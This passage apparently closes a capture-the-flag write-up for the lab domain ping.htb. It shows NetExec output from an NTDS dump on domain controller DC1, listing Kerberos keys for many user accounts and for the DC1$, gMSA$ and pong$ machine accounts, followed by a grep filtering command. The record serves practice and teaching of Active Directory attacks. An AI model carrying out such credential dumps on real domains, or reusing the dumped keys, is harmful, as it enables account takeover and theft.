SMB         DC1.ping.htb    445    DC1              R.Robins:aes128-cts-hmac-sha1-96:323550366c8412614c528003e4e45644
SMB         DC1.ping.htb    445    DC1              R.Robins:des-cbc-md5:9e4fcdb37362cdce
SMB         DC1.ping.htb    445    DC1              P.Pollek:aes256-cts-hmac-sha1-96:80707fa51025e7d6b9b2a78eef80dc8f57adfd7279d318a4a7293120da16cdb9
SMB         DC1.ping.htb    445    DC1              P.Pollek:aes128-cts-hmac-sha1-96:cc2d981b2b3a330c31e1f714c2c2c40e
SMB         DC1.ping.htb    445    DC1              P.Pollek:des-cbc-md5:5dae528cf70ba737
SMB         DC1.ping.htb    445    DC1              O.Plinski:aes256-cts-hmac-sha1-96:68903c7bc5a8befba66d545995ac0528bc4aac83b3dfa6e4b096c10e34fea4bc
SMB         DC1.ping.htb    445    DC1              O.Plinski:aes128-cts-hmac-sha1-96:440547a950a2985b2067b70ef4877507
SMB         DC1.ping.htb    445    DC1              O.Plinski:des-cbc-md5:91ad681adf4a5457
SMB         DC1.ping.htb    445    DC1              V.Vodomir:aes256-cts-hmac-sha1-96:6da880facead97bdcd66c3b25dc21a1aa16f14bf74004bad598a7908104cbe7f
SMB         DC1.ping.htb    445    DC1              V.Vodomir:aes128-cts-hmac-sha1-96:fb0c7af60798abfccab24a26ccf65305
SMB         DC1.ping.htb    445    DC1              V.Vodomir:des-cbc-md5:314c329716b0ceda
SMB         DC1.ping.htb    445    DC1              D.MacKenzie:aes256-cts-hmac-sha1-96:14e32344d295b887832b4cb020645ffded6b9070eccd833768cf48e69164651b
SMB         DC1.ping.htb    445    DC1              D.MacKenzie:aes128-cts-hmac-sha1-96:4c3502073333b822ef97cb8fb20c654a
SMB         DC1.ping.htb    445    DC1              D.MacKenzie:des-cbc-md5:9bab3b201a6e894c
SMB         DC1.ping.htb    445    DC1              P.Vandeval:aes256-cts-hmac-sha1-96:baeb95e5a716c2a418dd0f79ac55a52e6ca98b5a97594c1ba2f847b447effaff
SMB         DC1.ping.htb    445    DC1              P.Vandeval:aes128-cts-hmac-sha1-96:f8c79571cbb435be621704471b5e87c9
SMB         DC1.ping.htb    445    DC1              P.Vandeval:des-cbc-md5:0bb3a808e662020b
SMB         DC1.ping.htb    445    DC1              T.Yang:aes256-cts-hmac-sha1-96:789139902d2f6eac5a429950cb9ee4f3e5878eb92736ef05dba65cfa37a80ebe
SMB         DC1.ping.htb    445    DC1              T.Yang:aes128-cts-hmac-sha1-96:dc7ec6a270f452aee9c22dec2e08de3c
SMB         DC1.ping.htb    445    DC1              T.Yang:des-cbc-md5:679ea86bd0b0ef5d
SMB         DC1.ping.htb    445    DC1              N.Neri:aes256-cts-hmac-sha1-96:75b1fba73117c24d3b2afb22e238ed50b5cecda7c2d2e337cbb5352a14180c13
SMB         DC1.ping.htb    445    DC1              N.Neri:aes128-cts-hmac-sha1-96:05674c75ed4821b687a29a7f6420192e
SMB         DC1.ping.htb    445    DC1              N.Neri:des-cbc-md5:8c5ec431e092b3f4
SMB         DC1.ping.htb    445    DC1              W.Williams:aes256-cts-hmac-sha1-96:37d3b543929d2e8c20848bae188552f0a5ecd8f0f5371eee8ef6a091d5383580
SMB         DC1.ping.htb    445    DC1              W.Williams:aes128-cts-hmac-sha1-96:ee3f332388b2aa8f7a666675efe3a0c3
SMB         DC1.ping.htb    445    DC1              W.Williams:des-cbc-md5:70433edaa831c8ae
SMB         DC1.ping.htb    445    DC1              K.Podroski:aes256-cts-hmac-sha1-96:ab0c6d5bc22fc3ea3edb9bab264c3cce6cad259a75e08346d685e79a6e90b9e8
SMB         DC1.ping.htb    445    DC1              K.Podroski:aes128-cts-hmac-sha1-96:10d7af9990a4cf479756cc036957b446
SMB         DC1.ping.htb    445    DC1              K.Podroski:des-cbc-md5:2f049dc7eadcfe5d
SMB         DC1.ping.htb    445    DC1              G.James:aes256-cts-hmac-sha1-96:6b644e196e1c879240bf20e312368fb4dd7417b4ccda2565416df69939e5cc0a
SMB         DC1.ping.htb    445    DC1              G.James:aes128-cts-hmac-sha1-96:6bcb5bc52f85bd548fac190b825b62b3
SMB         DC1.ping.htb    445    DC1              G.James:des-cbc-md5:61d673c70770cd62
SMB         DC1.ping.htb    445    DC1              DC1$:aes256-cts-hmac-sha1-96:7e1352899cf2401de58146cf17f0a38c1896c0029e89bacd9bf196b9b2987fb0
SMB         DC1.ping.htb    445    DC1              DC1$:aes128-cts-hmac-sha1-96:4c8a768c8b815e1e705307f83daf0fc7
SMB         DC1.ping.htb    445    DC1              DC1$:des-cbc-md5:f816a78023cbcd92
SMB         DC1.ping.htb    445    DC1              gMSA$:aes256-cts-hmac-sha1-96:256a83096bb1f6743b9fedb1616383b6d564c5d5dd85baf6e1d8308522addc55
SMB         DC1.ping.htb    445    DC1              gMSA$:aes128-cts-hmac-sha1-96:d15d3503df570694d742b0c61e3c0401
SMB         DC1.ping.htb    445    DC1              gMSA$:des-cbc-md5:9e3b9bc215857a75
SMB         DC1.ping.htb    445    DC1              pong$:aes256-cts-hmac-sha1-96:31ac84034a64060a216d2c0fbda265892bd41d90dabff122406c0122f7dbf545
SMB         DC1.ping.htb    445    DC1              pong$:aes128-cts-hmac-sha1-96:e83cb1978f5334573b74e78ef5dea60f
SMB         DC1.ping.htb    445    DC1              pong$:des-cbc-md5:040b2f542c0eabda
SMB         DC1.ping.htb    445    DC1              [+] Dumped 28 NTDS hashes to /root/.nxc/logs/ntds/DC1_DC1.ping.htb_2026-04-26_233327.ntds of which 25 were added to the database
SMB         DC1.ping.htb    445    DC1              [+] Dumped 81 Kerberos keys to /root/.nxc/logs/ntds/DC1_DC1.ping.htb_2026-04-26_233327.ntds.kerberos
SMB         DC1.ping.htb    445    DC1              [*] To extract only enabled accounts from the output file, run the following command:
SMB         DC1.ping.htb    445    DC1              [*] grep -iv disabled /root/.nxc/logs/ntds/DC1_DC1.ping.htb_2026-04-26_233327.ntds | cut -d ':' -f1
```

_Happy Hacking :)_